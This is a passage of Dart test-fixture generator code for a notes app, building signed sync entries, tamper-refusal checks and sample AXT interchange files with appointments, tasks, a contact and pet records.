  Store.open(path, newKey: () => SigningKey.fromSeed(_seed)).close();
  final db = sqlite3.open(path);
  try {
    final rows = db.select(
      "SELECT sql FROM sqlite_master WHERE sql IS NOT NULL AND name NOT LIKE 'sqlite_%' ORDER BY name",
    );
    final version = db.select('PRAGMA user_version').first.columnAt(0);
    return '${[for (final row in rows) '${row['sql']};', 'PRAGMA user_version = $version;'].join('\n')}\n';
  } finally {
    db.close();
  }
}

/// Entries signed by the writer's key, with the exact bytes the
/// signature covers: awkward text, a null value, and edits with an empty
/// and a two-Device causal context.
Map<String, Object?> _signing() {
  final key = SigningKey.fromSeed(_seed);
  const date = '2026-01-01T10:00:00.000Z';
  const recorded = '2026-01-01T10:00:00.123456Z';
  final device = deviceIdFromKey(key.publicKey);
  final bytes = entryBytes(
    device: device,
    dseq: 7,
    entity: 'note:0001',
    field: 'text',
    value: _awkward,
    dateIso: date,
    author: 'Ada "the writer"',
    recordedIso: recorded,
  );
  final nullBytes = entryBytes(
    device: device,
    dseq: 8,
    entity: 'note:0001',
    field: 'trashed',
    value: null,
    dateIso: date,
    author: '',
    recordedIso: recorded,
  );
  final ctxBytes = [
    for (final ctx in ['', 'a1b2:3 c4d5:12'])
      (
        ctx,
        entryBytes(
          device: device,
          dseq: 9,
          entity: 'note:0001',
          field: 'text',
          value: 'Edited',
          dateIso: date,
          author: '',
          recordedIso: recorded,
          ctx: ctx,
        ),
      ),
  ];
  return {
    'seed': key.seedHex,
    'publicKey': key.publicBase64,
    'device': device,
    'code': key.code,
    'entries': [
      {
        'device': device,
        'dseq': 7,
        'entity': 'note:0001',
        'field': 'text',
        'value': _awkward,
        'date': date,
        'author': 'Ada "the writer"',
        'recorded': recorded,
        'bytes': base64.encode(bytes),
        'sig': key.sign(bytes),
      },
      {
        'device': device,
        'dseq': 8,
        'entity': 'note:0001',
        'field': 'trashed',
        'value': null,
        'date': date,
        'author': '',
        'recorded': recorded,
        'bytes': base64.encode(nullBytes),
        'sig': key.sign(nullBytes),
      },
      for (final (ctx, bytes) in ctxBytes)
        {
          'device': device,
          'dseq': 9,
          'entity': 'note:0001',
          'field': 'text',
          'value': 'Edited',
          'date': date,
          'author': '',
          'recorded': recorded,
          'ctx': ctx,
          'bytes': base64.encode(bytes),
          'sig': key.sign(bytes),
        },
    ],
  };
}

/// A later version's entries (ADR 0019): one with a key this version
/// does not know, which applies, and one of structure version 2 with a
/// key more, which is kept and passed on but not applied; signed with
/// those keys. A Device of this version takes them in and passes them on
/// byte for byte; the same lines with a key changed or added on the way
/// are refused.
void _versionsFixture(Directory root) {
  final out = Directory('${root.path}/versions');
  final writer = _store();
  final reader = Store.inMemory(
    clock: _clock,
    newKey: () => SigningKey.fromSeed(_joinerSeed),
  );
  try {
    final note = Notes(writer).capture('Kept as it came');
    final key = writer.signingKey;
    final device = writer.deviceId;
    var dseq = writer.versionVector()[device] ?? 0;
    // Lines as a later version writes them: the keys of version 1 in
    // their order, then its own, sorted.
    Map<String, Object?> later(
      String field,
      String value,
      Map<String, Object?> extra,
    ) {
      dseq++;
      final date = _clock().toUtc().toIso8601String();
      final sig = key.sign(
        entryBytes(
          device: device,
          dseq: dseq,
          entity: note.id,
          field: field,
          value: value,
          dateIso: date,
          author: 'Ada',
          recordedIso: date,
          extra: extra,
        ),
      );
      return {
        'device': device,
        'dseq': dseq,
        'entity': note.id,
        'field': field,
        'value': value,
        'date': date,
        'author': 'Ada',
        'recorded': date,
        'sig': sig,
        ...extra,
      };
    }

    final unknown = later(
      'text',
      const StoredText.plain('Edited by a later version').encode(),
      {
        'later': {'b': 2, 'a': 'x'},
      },
    );
    final v2 = later(
      'text',
      const StoredText.plain('Not applied here').encode(),
      {'more': 'kept', 'v': 2},
    );
    final lines = [
      for (final e in writer.allEntries()) e.wire,
      canonicalEntry(unknown),
      canonicalEntry(v2),
    ];
    _write(File('${out.path}/incoming.jsonl'), '${lines.join('\n')}\n');
    final record = writer.ownKeyRecord;
    _write(File('${out.path}/key.json'), '${_json.convert(record.toJson())}\n');
    final tampered = [
      canonicalEntry({...unknown, 'later': 'changed'}),
      canonicalEntry({...v2, 'v': 3}),
      canonicalEntry({...v2, 'added': true}),
    ];
    _write(File('${out.path}/tampered.jsonl'), '${tampered.join('\n')}\n');

    final report = ImportReport();
    final refused = reader.applyEntries(
      [
        for (final line in tampered)
          Entry.fromJson(jsonDecode(line) as Map<String, dynamic>, text: line),
      ],
      keys: [record],
      report: report,
    );
    final applied = reader.applyEntries(
      [
        for (final line in lines)
          Entry.fromJson(jsonDecode(line) as Map<String, dynamic>, text: line),
      ],
      keys: [record],
    );
    final forwarded = [for (final e in reader.entriesSince(const {})) e.wire];
    _write(File('${out.path}/forwarded.jsonl'), '${forwarded.join('\n')}\n');
    final text = Notes(reader).byId(note.id)?.text;
    _write(
      File('${out.path}/expected.json'),
      '${_json.convert({
        'refused': report.refusedCount,
        'refusedApplied': refused.length,
        'applied': [for (final e in applied) e.id],
        'vector': reader.versionVector(),
        'text': text,
      })}\n',
    );
  } finally {
    writer.close();
    reader.close();
  }
}

/// The marks over a region around the origin, negative cells included.
/// Texts given as the symbol of an Area (obf-1426): emoji of every kind,
/// then what is none, or more than one.
const _emoji = [
  '\u{1F680}',
  ' \u{1F680} ',
  '\u{1F1E9}\u{1F1EA}',
  '\u{1F468}\u{200D}\u{1F469}\u{200D}\u{1F467}',
  '\u{1F44D}\u{1F3FD}',
  '\u{2764}',
  '\u{2764}\u{FE0F}',
  '\u{2764}\u{FE0E}',
  '1\u{FE0F}\u{20E3}',
  '1\u{20E3}',
  '#\u{FE0F}\u{20E3}',
  '\u{1F3F4}\u{E0067}\u{E0062}\u{E0073}\u{E0063}\u{E0074}\u{E007F}',
  '\u{1F3F4}\u{E0067}\u{E0062}',
  '\u{1F9D1}\u{1F3FB}\u{200D}\u{2764}\u{FE0F}\u{200D}\u{1F48B}\u{200D}\u{1F9D1}\u{1F3FF}',
  '\u{263A}',
  '\u{A9}',
  '\u{2642}\u{FE0F}',
  '\u{1FAD6}',
  '',
  '  ',
  'a',
  '1',
  '\u{1F680}\u{1F438}',
  '\u{1F680}a',
  'a\u{1F680}',
  '\u{1F1E9}',
  '\u{1F1E9}\u{1F1EA}\u{1F1EB}\u{1F1F7}',
  '\u{200D}',
  '\u{FE0F}',
  '\u{1F680}\u{200D}',
  '\u{200D}\u{1F680}',
  '\u{1F44D}\u{1F3FD}\u{1F3FD}',
  '1\u{20E3}\u{FE0F}',
  '12\u{20E3}',
  'home',
];

Map<String, Object?> _questionMarks() => {
  'shapes': [
    for (final shape in questionMarkShapes)
      {'strokes': shape.strokes, 'dot': shape.dot, 'weight': shape.weight},
  ],
  'seed': questionMarkSeed,
  'region': [-400, -300, 700, 500],
  'marks': [
    for (final m in questionMarksIn(-400, -300, 700, 500))
      {
        'shape': m.shape,
        'x': m.x,
        'y': m.y,
        'size': m.size,
        'rotation': m.rotation,
      },
  ],
  'otherSeed': [
    for (final m in questionMarksIn(0, 0, 300, 300, seed: 1))
      {
        'shape': m.shape,
        'x': m.x,
        'y': m.y,
        'size': m.size,
        'rotation': m.rotation,
      },
  ],
};

/// Where the AXT files both cores read lie, beside the desktop core's
/// fixture test and outside the corpus written anew here: their bytes are
/// not the same twice, as the library draws its sync marker and the low
/// bits of each version at random (ADR 0056). With `UPDATE_AXT=1` the
/// generator writes `from-dart.axt` and `catalog.axt` again, and the
/// desktop core's fixture test `from-rust.axt`, which it also writes
/// when it is missing.
const _axtFiles = '../../desktop/crates/oldbrainfix-core/tests/axt';

/// A file of another app, signed by a key of its own: an Appointment at
/// 10:00 in Berlin's winter time with reminders a day and 20 minutes
/// before it and one after, a Task done on its due day repeating
/// monthly, and a Memo, a type no example of AXT names.
Future<Uint8List> _catalogAxt() async {
  final memo = TypeDescription.fromJson({
    'name': 'memo',
    'doc': 'A memo.',
    'texts': <String, Object?>{},
    'kind': {
      'axt.ObjectField': {
        'name': 'org.example.Memo',
        'version': 1,
        'fields': [
          {
            'name': 'text',
            'doc': 'The text.',
            'texts': <String, Object?>{},
            'required': true,
            'kind': {'axt.StringField': <String, Object?>{}},
          },
        ],
      },
    },
  });
  final node = await AxtNode.open(
    store: _AxtMemory(),
    signingSeed: Uint8List.fromList(List.generate(32, (i) => 200 - i)),
    manifest: {
      'app_name': 'cat-a-log',
      'app_url': null,
      'formats': [1],
      'takes': <Object?>[],
      'any_type': null,
      'sends': null,
      'encryption_key': null,
      'relay': null,
    },
    clock: () => DateTime.utc(2026, 11, 20),
  );
  Map<String, Object?> wall(int y, int m, int d, int h, [int? instant]) => {
    'year': y,
    'month': m,
    'day': d,
    'hour': h,
    'minute': 0,
    'second': 0,
    'millisecond': 0,
    'zone': instant == null ? null : 'Europe/Berlin',
    'offset_seconds': instant == null ? null : 3600,
    'instant_ms': instant,
  };
  Map<String, Object?> before(int days, int millis) => {
    'months': 0,
    'days': days,
    'millis': millis,
  };
  TypeDescription example(String text) =>
      TypeDescription.fromJson(jsonDecode(text));
  return node.writeFile([
    OutgoingRecord(
      '0b9a8f1e-3c2d-4e5f-8a7b-6c5d4e3f2a10',
      example(axtAppointmentDescription),
      {
        'title': 'Vet: Mia',
        'start': wall(
          2026,
          12,
          3,
          10,
          DateTime.utc(2026, 12, 3, 9).millisecondsSinceEpoch,
        ),
        'end': null,
        'all_day': false,
        'location': 'Main Street 4',
        'notes': 'Bring the booklet',
        'reminders': [before(-1, 0), before(0, -1200000), before(0, 600000)],
        'relations': <Object?>[],
        'extensions': <Object?>[],
      },
    ),
    OutgoingRecord(
      '1c2d3e4f-5a6b-4c7d-8e9f-a0b1c2d3e4f5',
      example(axtTaskDescription),
      {
        'title': 'Order food',
        'notes': 'The dry kind',
        'due': wall(2026, 11, 18, 0),
        'due_all_day': true,
        'repeat': 'FREQ=MONTHLY',
        'done': true,
        'done_at': null,
        'priority': 'NONE',
        'relations': <Object?>[],
        'extensions': <Object?>[],
      },
    ),
    OutgoingRecord('2d3e4f5a-6b7c-4d8e-9fa0-b1c2d3e4f5a6', memo, {
      'text': 'Not for Old Brain Fix',
    }),
  ]);
}

/// A later file of the key [seed] at [at], with [records]: what the
/// generator writes as another app would, deletions among them.
Future<Uint8List> _laterAxt(
  Uint8List seed,
  DateTime at,
  List<OutgoingRecord> records,
) async {
  final node = await AxtNode.open(
    store: _AxtMemory(),
    signingSeed: seed,
    manifest: axtManifest,
    readers: [
      for (final text in [
        axtNoteDescription,
        axtTaskDescription,
        axtAppointmentDescription,
      ])
        TypeDescription.fromJson(jsonDecode(text)),
    ],
    clock: () => at,
  );
  return node.writeFile(records);
}

/// Ada's later file (obf-1147), signed with her key a day after the
/// desktop core's: Shopping and Garden as Notes again, Dentist and Pills
/// deleted, Walk at another time and count, Bins without its Routine,
/// Plants as a Note under its Task's id, and a new Note Tea.
Future<Uint8List> _adaLaterAxt(Uint8List seed, List<String> ids) {
  final [shopping, garden, dentist, pills, walk, bins, plants, ...] = ids;
  final note = TypeDescription.fromJson(jsonDecode(axtNoteDescription));
  final task = TypeDescription.fromJson(jsonDecode(axtTaskDescription));
  Map<String, Object?> asNote(String text, {bool markdown = false}) => {
    'title': text.split('\n').first.replaceAll('# ', ''),
    'text': text,
    'format': markdown ? 'MARKDOWN' : 'PLAIN',
    'created': null,
    'updated': null,
    'tags': <Object?>[],
    'relations': <Object?>[],
    'extensions': <Object?>[],
  };
  Map<String, Object?> asTask(String title, String notes, {String? repeat}) => {
    'title': title,
    'notes': notes,
    'due': repeat == null
        ? null
        : {
            'year': 2026,
            'month': 11,
            'day': 2,
            'hour': 7,
            'minute': 15,
            'second': 0,
            'millisecond': 0,
            'zone': null,
            'offset_seconds': null,
            'instant_ms': null,
          },
    'due_all_day': false,
    'repeat': repeat,
    'done': false,
    'done_at': null,
    'priority': 'NONE',
    'relations': <Object?>[],
    'extensions': <Object?>[],
  };
  return _laterAxt(seed, DateTime.utc(2026, 11, 26), [
    OutgoingRecord(
      axtRecordId(shopping, AxtTypes.note),
      note,
      asNote('Shopping\nMilk, #Eggs ☐ and bread'),
    ),
    OutgoingRecord(
      axtRecordId(garden, AxtTypes.note),
      note,
      asNote('# Garden\nWater the roses and the tulips', markdown: true),
    ),
    OutgoingRecord.deleted(axtRecordId(dentist, AxtTypes.task)),
    OutgoingRecord.deleted(axtRecordId(pills, AxtTypes.task)),
    OutgoingRecord(
      axtRecordId(walk, AxtTypes.task),
      task,
      asTask('Walk', 'Around the park', repeat: 'FREQ=DAILY;COUNT=3'),
    ),
    OutgoingRecord(
      axtRecordId(bins, AxtTypes.task),
      task,
      asTask('Bins out', 'Blue bin this week'),
    ),
    OutgoingRecord(axtRecordId(plants, AxtTypes.task), note, asNote('Plants')),
    OutgoingRecord('5f6a7b8c-9d0e-4f1a-8b2c-3d4e5f6a7b8c', note, asNote('Tea')),
  ]);
}

/// The catalog's later file (obf-1147), a day after it: the Appointment
/// an hour later for two with one reminder a day before, the Task and
/// the Memo deleted, and a Note under the id of Ada's Shopping.
Future<Uint8List> _catalogLaterAxt(String shopping) {
  final appointment = TypeDescription.fromJson(
    jsonDecode(axtAppointmentDescription),
  );
  final note = TypeDescription.fromJson(jsonDecode(axtNoteDescription));
  return _laterAxt(
    Uint8List.fromList(List.generate(32, (i) => 200 - i)),
    DateTime.utc(2026, 11, 21),
    [
      OutgoingRecord('0b9a8f1e-3c2d-4e5f-8a7b-6c5d4e3f2a10', appointment, {
        'title': 'Vet: Mia and Leo',
        'start': {
          'year': 2026,
          'month': 12,
          'day': 3,
          'hour': 11,
          'minute': 0,
          'second': 0,
          'millisecond': 0,
          'zone': 'Europe/Berlin',
          'offset_seconds': 3600,
          'instant_ms': DateTime.utc(2026, 12, 3, 10).millisecondsSinceEpoch,
        },
        'end': null,
        'all_day': false,
        'location': 'Main Street 4',
        'notes': 'Bring both booklets',
        'reminders': [
          {'months': 0, 'days': -1, 'millis': 0},
        ],
        'relations': <Object?>[],
        'extensions': <Object?>[],
      }),
      OutgoingRecord.deleted('1c2d3e4f-5a6b-4c7d-8e9f-a0b1c2d3e4f5'),
      OutgoingRecord.deleted('2d3e4f5a-6b7c-4d8e-9fa0-b1c2d3e4f5a6'),
      OutgoingRecord(axtRecordId(shopping, AxtTypes.note), note, {
        'title': 'Not from Ada',
        'text': 'Not from Ada',
        'format': 'PLAIN',
        'created': null,
        'updated': null,
        'tags': <Object?>[],
        'relations': <Object?>[],
        'extensions': <Object?>[],
      }),
    ],
  );
}

/// The catalog's file of other types (obf-1033, ADR 0085), two days
/// after its first: a Visit, a type no example of AXT names, with a field
/// of each kind its text shows and relations, to the Person later in the
/// file twice under one kind, to a record of another sender, to the
/// catalog's Appointment taken before, to itself and to a thing outside
/// AXT; a Person with a relation back; and a Visit without a title.
Future<Uint8List> _typesAxt() async {
  Map<String, Object?> field(String name, String label, Object kind) => {
    'name': name,
    'doc': 'A field.',
    'texts': label.isEmpty ? <String, Object?>{} : {'label': label},
    'kind': kind,
  };
  const none = <String, Object?>{};
  final visit = TypeDescription.fromJson({
    'name': 'visit',
    'doc': 'A visit.',
    'texts': {'label': 'Visit'},
    'kind': {
      'axt.ObjectField': {
        'name': 'org.example.v1.Visit',
        'version': 1,
        'title': 'title',
        'fields': [
          field('title', 'Title', {'axt.StringField': none}),
          field('day', 'Day', {'axt.DateField': none}),
          field('since', 'Since', {'axt.DateField': none}),
          field('starts', 'Starts', {
            'axt.DateTimeField': {'anchor': 'LOCAL'},
          }),
          field('at', 'At', {'axt.TimeField': none}),
          field('kind', 'Kind', {
            'axt.EnumField': {
              'name': 'VisitKind',
              'symbols': [
                {
                  'symbol': 'CHECK',
                  'texts': {'label': 'Check-up'},
                },
                {'symbol': 'SHOT', 'texts': none},
              ],
              'fallback': 'CHECK',
            },
          }),
          field('paid', 'Paid', {'axt.BooleanField': none}),
          field('weight', 'Weight', {'axt.DoubleField': none}),
          field('took', 'Took', {'axt.DurationField': none}),
          field('items', 'Items', {
            'axt.ListField': {
              'items': {
                'name': 'items',
                'doc': 'One item.',
                'texts': none,
                'kind': {
                  'axt.ObjectField': {
                    'name': 'VisitItem',
                    'fields': [
                      field('name', '', {'axt.StringField': none}),
                      field('count', '', {'axt.IntField': none}),
                    ],
                  },
                },
              },
            },
          }),
          field('tags', 'Tags', {
            'axt.MapField': {
              'values': {
                'name': 'tags',
                'doc': 'A tag.',
                'texts': none,
                'kind': {'axt.StringField': none},
              },
            },
          }),
          field('code', '', {'axt.LongField': none}),
          field('notes', 'Notes', {
            'axt.StringField': {'multiline': true},
          }),
          field('scan', 'Scan', {'axt.BytesField': none}),
          field('links', 'Links', {'axt.RelationField': none}),
        ],
      },
    },
  });
  final person = TypeDescription.fromJson(jsonDecode(axtPersonDescription));
  const visitId = '7c8d9e0f-1a2b-4c3d-8e4f-5a6b7c8d9e0f';
  const adaId = '8d9e0f1a-2b3c-4d4e-9f5a-6b7c8d9e0f1a';
  const bareId = '9e0f1a2b-3c4d-4e5f-8a6b-7c8d9e0f1a2b';
  Map<String, Object?> relation(
    String id,
    String kind,
    Map<String, Object?> target, [
    String note = '',
  ]) => {
    'id': id,
    'kind': kind,
    'target': target,
    'note': note,
    'start': null,
    'end': null,
    'attributes': <String, Object?>{},
  };
  Map<String, Object?> record(String id, [Uint8List? sender]) => {
    'id': id,
    'sender': sender,
    'type': '',
    'text': '',
  };
  final node = await AxtNode.open(
    store: _AxtMemory(),
    signingSeed: Uint8List.fromList(List.generate(32, (i) => 200 - i)),
    manifest: {
      'app_name': 'cat-a-log',
      'app_url': null,
      'formats': [1],
      'takes': <Object?>[],
      'any_type': null,
      'sends': null,
      'encryption_key': null,
      'relay': null,
    },
    clock: () => DateTime.utc(2026, 11, 22),
  );
  return node.writeFile([
    OutgoingRecord(visitId, visit, {
      'title': 'Vet visit',
      'day': {'year': 2026, 'month': 12, 'day': 24},
      'since': {'year': null, 'month': 3, 'day': 15},
      'starts': {
        'year': 2026,
        'month': 12,
        'day': 3,
        'hour': 10,
        'minute': 30,
        'second': 0,
        'millisecond': 0,
        'zone': 'Europe/Berlin',
        'offset_seconds': 3600,
        'instant_ms': DateTime.utc(2026, 12, 3, 9, 30).millisecondsSinceEpoch,
      },
      'at': {'hour': 9, 'minute': 45, 'second': 0, 'millisecond': 0},
      'kind': 'CHECK',
      'paid': true,
      'weight': 4.25,
      'took': {'months': 1, 'days': 2, 'millis': 10800000},
      'items': [
        {'name': 'Food', 'count': 2},
        {'name': 'Toy', 'count': null},
      ],
      'tags': {'size': 'small', 'colour': 'brown'},
      'code': 1234567890123,
      'notes': 'First line\r\nSecond line  ',
      'scan': Uint8List.fromList([1, 2, 3]),
      'links': [
        relation(
          'c1c1c1c1-0000-4000-8000-000000000001',
          'org.example.v1.patient',
          record(adaId),
        ),
        relation(
          'c1c1c1c1-0000-4000-8000-000000000002',
          'org.example.v1.patient',
          record(adaId),
        ),
        relation(
          'c1c1c1c1-0000-4000-8000-000000000003',
          'axt.related',
          record(adaId, Uint8List.fromList(List.filled(32, 7))),
        ),
        relation(
          'C1C1C1C1-0000-4000-8000-000000000004',
          'axt.related',
          record('0b9a8f1e-3c2d-4e5f-8a7b-6c5d4e3f2a10'),
          'Booked then',
        ),
        relation(
          'c1c1c1c1-0000-4000-8000-000000000005',
          'axt.related',
          record(visitId),
        ),
        relation('c1c1c1c1-0000-4000-8000-000000000006', 'axt.related', {
          'uri': 'https://example.org/visit',
          'text': '',
        }),
      ],
    }, withLinks: true),
    OutgoingRecord(adaId, person, {
      'display_name': '',
      'prefix': 'Dr.',
      'given_name': ' Ada ',
      'middle_name': '',
      'family_name': 'Lovelace\nByron',
      'suffix': '',
      'birthday': {'year': 1815, 'month': 12, 'day': 10},
      'phones': [
        {'label': 'mobile', 'number': ' 0171 555 '},
        {'label': 'work', 'number': ''},
      ],
      'emails': [
        {'label': '', 'address': 'ada@example.org'},
      ],
      'addresses': [
        {
          'label': 'home',
          'street': "12 St James's Square\n\n  Flat 2 ",
          'postal_code': 'SW1',
          'locality': 'London',
          'region': '',
          'country': 'GB',
        },
      ],
      'notes': 'Met at the museum\n',
      'relations': [
        relation(
          'd2d2d2d2-0000-4000-8000-000000000001',
          'axt.related',
          record(visitId),
          'Yearly',
        ),
      ],
      'extensions': <Object?>[],
    }, withLinks: true),
    OutgoingRecord(bareId, visit, {
      'title': '',
      'day': null,
      'since': null,
      'starts': null,
      'at': null,
      'kind': 'SHOT',
      'paid': false,
      'weight': 72.0,
      'took': {'months': 0, 'days': 0, 'millis': -900000},
      'items': <Object?>[],
      'tags': <String, Object?>{},
      'code': null,
      'notes': null,
      'scan': null,
      'links': <Object?>[],
    }),
  ]);
}

/// The catalog's file of a cat (obf-1289), a day after its file of other
/// types, as cat(a)log sends one: AXT's `Pet` Mia and her kitten Leo,
/// who links to her as his mother; her weights as `Measurement`s, one
/// linked to her and naming her as its `subject`, one naming her alone
/// with notes of two lines, one naming no Pet of the file; her
/// temperature in `Cel`; and a vet visit for both as an `Appointment`
/// linked to each. The descriptions carry emoji and help texts as
/// AXT's example types do, the microchip none (obf-1290). No real
/// cat(a)log export was at hand: the records follow AXT's example types
/// and cat(a)log's code.
Future<Uint8List> _petsAxt() async {
  Map<String, Object?> field(
    String name,
    String label,
    Object kind, {
    bool required = false,
    String emoji = '',
    String help = '',
  }) => {
    'name': name,
    'doc': 'A field.',
    'texts': {'label': label, 'emoji': emoji, 'help': help},
    'required': required,
    'kind': kind,
  };
  const none = <String, Object?>{};
  final pet = TypeDescription.fromJson({
    'name': 'pet',
    'doc': 'A pet: an animal the user keeps, such as a cat or a dog.',
    'texts': {
      'label': 'Pet',
      'emoji': '🐾',
      'help': 'An animal that is kept, such as a cat or a dog.',
    },
    'kind': {
      'axt.ObjectField': {
        'name': 'axt.example.v1.Pet',
        'version': 1,
        'title': 'name',
        'fields': [
          field('name', 'Name', {'axt.StringField': none}, emoji: '🏷️'),
          field('species', 'Species', {'axt.StringField': none}, emoji: '🐈'),
          field('breed', 'Breed', {'axt.StringField': none}, emoji: '🧬'),
          field('sex', 'Sex', emoji: '⚧️', {
            'axt.EnumField': {
              'name': 'PetSex',
              'symbols': [
                {
                  'symbol': 'UNKNOWN',
                  'texts': {'label': 'Unknown'},
                },
                {
                  'symbol': 'FEMALE',
                  'texts': {'label': 'Female', 'emoji': '♀️'},
                },
                {
                  'symbol': 'MALE',
                  'texts': {'label': 'Male', 'emoji': '♂️'},
                },
              ],
              'fallback': 'UNKNOWN',
            },
          }),
          field('neutered', 'Neutered', {
            'axt.BooleanField': none,
          }, emoji: '✂️'),
          field('birthday', 'Birthday', {'axt.DateField': none}, emoji: '🎂'),
          field('microchip', 'Microchip', {'axt.StringField': none}),
          field('notes', 'Notes', {
            'axt.StringField': {'multiline': true},
          }),
          field('relations', 'Relations', {'axt.RelationField': none}),
          field('extensions', 'Extensions', {'axt.ExtensionField': none}),
        ],
      },
    },
  });
  final measurement = TypeDescription.fromJson({
    'name': 'measurement',
    'doc': 'One measured value or count at a point in time.',
    'texts': {
      'label': 'Measurement',
      'emoji': '📈',
      'help':
          'A measured value or a count at a point in time, such as a weight.',
    },
    'kind': {
      'axt.ObjectField': {
        'name': 'axt.example.v1.Measurement',
        'version': 1,
        'title': 'quantity',
        'fields': [
          field('quantity', 'Quantity', {'axt.StringField': none}, emoji: '📋'),
          field(
            'value',
            'Value',
            {'axt.DoubleField': none},
            required: true,
            emoji: '🔢',
          ),
          field('unit', 'Unit', {
            'axt.UcumField': {'default': '1'},
          }, emoji: '📐'),
          field(
            'measured_at',
            'Measured at',
            {
              'axt.DateTimeField': {'anchor': 'INSTANT'},
            },
            required: true,
            emoji: '🕒',
          ),
          field('subject', 'Subject', {'axt.StringField': none}, emoji: '🎯'),
          field('notes', 'Notes', {
            'axt.StringField': {'multiline': true},
          }),
          field('relations', 'Relations', {'axt.RelationField': none}),
          field('extensions', 'Extensions', {'axt.ExtensionField': none}),
        ],
      },
    },
  });
  const miaId = 'e1a2b3c4-d5e6-4f70-8192-a3b4c5d6e7f8';
  const leoId = 'f2b3c4d5-e6f7-4081-92a3-b4c5d6e7f809';
  Map<String, Object?> toPet(
    String id,
    String target,
    String name, [
    String kind = 'axt.related',
    Map<String, Object?> attributes = const {},
  ]) => {
    'id': id,
    'kind': kind,
    'target': {
      'id': target,
      'sender': null,
      'type': 'axt.example.v1.Pet',
      'text': name,
    },
    'note': '',
    'start': null,
    'end': null,
    'attributes': attributes,
  };
  Map<String, Object?> floating(int d, int h, int m) => {
    'year': 2026,
    'month': 11,
    'day': d,
    'hour': h,
    'minute': m,
    'second': 0,
    'millisecond': 0,
    'zone': null,
    'offset_seconds': null,
    'instant_ms': null,
  };
  Map<String, Object?> weight(
    double grams,
    int day,
    String subject,
    List<Map<String, Object?>> links, {
    String quantity = 'Weight',
    String unit = 'g',
    String notes = '',
  }) => {
    'quantity': quantity,
    'value': grams,
    'unit': unit,
    'measured_at': floating(day, 8, 30),
    'subject': subject,
    'notes': notes,
    'relations': links,
    'extensions': <Object?>[],
  };
  Map<String, Object?> petValue(
    String name,
    String sex,
    Map<String, Object?>? birthday,
    List<Map<String, Object?>> links,
  ) => {
    'name': name,
    'species': 'Cat',
    'breed': 'European Shorthair',
    'sex': sex,
    'neutered': name == 'Mia' ? true : null,
    'birthday': birthday,
    'microchip': name == 'Mia' ? '276098106543210' : '',
    'notes': '',
    'relations': links,
    'extensions': <Object?>[],
  };
  final node = await AxtNode.open(
    store: _AxtMemory(),
    signingSeed: Uint8List.fromList(List.generate(32, (i) => 200 - i)),
    manifest: {
      'app_name': 'cat-a-log',
      'app_url': null,
      'formats': [1],
      'takes': <Object?>[],
      'any_type': null,
      'sends': null,
      'encryption_key': null,
      'relay': null,
    },
    clock: () => DateTime.utc(2026, 11, 23),
  );
  return node.writeFile([
    OutgoingRecord(
      miaId,
      pet,
      petValue('Mia', 'FEMALE', {'year': 2021, 'month': 4, 'day': 2}, []),
    ),
    OutgoingRecord(
      leoId,
      pet,
      petValue(
        'Leo',
        'MALE',
        {'year': 2025, 'month': 6, 'day': null},
        [
          toPet(
            '0c1d2e3f-4a5b-8c6d-9e7f-8091a2b3c4d5',
            miaId,
            'Mia',
            'axt.parent',
            {'role': 'mother'},
          ),
        ],
      ),
    ),
    OutgoingRecord(
      '1d2e3f4a-5b6c-8d7e-8f90-91a2b3c4d5e6',
      measurement,
      weight(4200, 1, 'Mia', [
        toPet('2e3f4a5b-6c7d-8e8f-9091-a2b3c4d5e6f7', miaId, 'Mia'),
      ]),
    ),
    OutgoingRecord(
      '3f4a5b6c-7d8e-8f90-a1b2-c3d4e5f60718',
      measurement,
      weight(4350, 15, 'Mia', [], notes: 'After the vet\nshe ate well'),
    ),
    OutgoingRecord(
      '8e9fa0b1-c2d3-8e45-b607-18293a4b5c6d',
      measurement,
      weight(38.6, 15, 'Mia', [], quantity: 'Temperature', unit: 'Cel'),
    ),
    OutgoingRecord(
      '4a5b6c7d-8e9f-8a01-b2c3-d4e5f6071829',
      measurement,
      weight(5100, 15, 'Tom', []),
    ),
    OutgoingRecord(
      '5b6c7d8e-9fa0-8b12-83d4-e5f60718293a',
      TypeDescription.fromJson(jsonDecode(axtAppointmentDescription)),
      {
        'title': 'Vet: vaccination',
        'start': floating(28, 9, 15),
        'end': null,
        'all_day': false,
        'location': '',
        'notes': 'Bring both carriers',
        'reminders': [
          {'months': 0, 'days': -1, 'millis': 0},
        ],
        'relations': [
          toPet('6c7d8e9f-a0b1-8c23-94e5-f60718293a4b', miaId, 'Mia'),
          toPet('7d8e9fa0-b1c2-8d34-a5f6-0718293a4b5c', leoId, 'Leo'),
        ],
        'extensions': <Object?>[],
      },
    ),
  ]);
}

/// The library's state for one file, in memory.
final class _AxtMemory implements AxtStore {
  final _values = <String, Uint8List>{};

  @override
  Future<Uint8List?> read(String key) async => _values[key];

  @override
  Future<void> write(String key, Uint8List value) async => _values[key] = value;

  @override
  Future<void> delete(String key) async => _values.remove(key);

  @override
  Future<List<String>> list(String prefix) async => [
    for (final k in _values.keys)
      if (k.startsWith(prefix)) k,
  ];

  @override
  Future<T> transaction<T>(Future<T> Function() body) => body();
}

Map<String, Object?> _axtFileJson(AxtFile file) => {
  'sender': file.sender,
  'shortFingerprint': file.shortFingerprint,
  'appName': file.appName,
  'fromOwnDevice': file.fromOwnDevice,
  'asks': file.asks,
  'records': [
    for (final r in file.records)
      {
        'id': r.id,
        'version': r.version,
        'type': r.type,
        'result': r.result,
        'kind': r.kind.code,
        'noteId': r.noteId,
        'kept': r.kept,
        'draft': switch (r.draft) {
          null => null,
          final d => {
            'text': d.text,
            'format': d.format,
            'schedule': switch (d.schedule) {
              null => null,
              final s => {
                'start': s.start.toString(),
                'times': [for (final t in s.times) t.toString()],
                'rule': s.rule?.format(),
              },
            },
            'done': d.done,
            'doneAt': d.doneAt?.toUtc().toIso8601String(),
            'headsUps': d.headsUps,
            'person': switch (d.person) {
              null => null,
              final p => {
                'prefix': p.prefix,
                'givenName': p.givenName,
                'middleName': p.middleName,
                'familyName': p.familyName,
                'suffix': p.suffix,
                'birthday': p.birthday?.value,
                'phones': [for (final x in p.phones) x.toJson()],
                'emails': [for (final x in p.emails) x.toJson()],
                'addresses': [for (final x in p.addresses) x.toJson()],
              },
            },
            'relations': [
              for (final x in d.relations)
                {
                  'id': x.id,
                  'kind': x.kind,
                  'target': x.target,
                  'sender': x.sender,
                  'note': x.note,
                },
            ],
            if (d.measure case final m?)
              'measure': {
                'quantity': m.quantity,
                'unit': m.unit,
                'value': m.value,
                'at': m.at.toUtc().toIso8601String(),
                'line': m.line,
              },
          },
        },
      },
  ],
};

/// Later files of both senders (obf-1147): Ben changes Garden and checks
